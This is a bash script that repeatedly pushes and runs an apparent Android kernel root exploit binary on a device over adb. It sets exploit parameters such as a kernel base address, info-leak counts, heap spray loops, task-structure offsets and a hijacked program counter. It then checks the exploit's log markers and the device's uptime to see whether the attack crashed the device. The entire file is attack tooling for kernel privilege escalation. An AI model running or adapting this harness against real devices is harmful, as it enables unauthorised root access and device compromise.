#!/bin/bash
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.k4
ENVS='G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_LEAK_N=40000 G12_LEAK_MIN=40 G12_STAMP_FX1=1 G12_FX1_TASKREL=0x800 G12_FX1_VERIFY=1 G12_FX1_LK_OFF=0x50 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1'
wait_up(){ for i in $(seq 1 40); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1; U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 25 ] 2>/dev/null && return 0; sleep 6; done; return 1; }
for a in 1 2 3 4; do
  wait_up || { echo "[$a] no device"; break; }
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  echo "[$a] md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
  timeout 150 $ADB shell "cd /data/local/tmp && rm -f gl12.log; $ENVS timeout 40 ./glfZ root >/dev/null 2>&1; echo rc=\$?" 2>&1|tail -1
  sleep 4
  echo "[$a] marks: $(timeout 20 $ADB shell 'grep -aE "comm_self|trig-loop|rq1|r1-" /data/local/tmp/gl12.log 2>/dev/null|tr "\n" "|"'|tr -d '\r')"
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "[$a] up=$U"
done
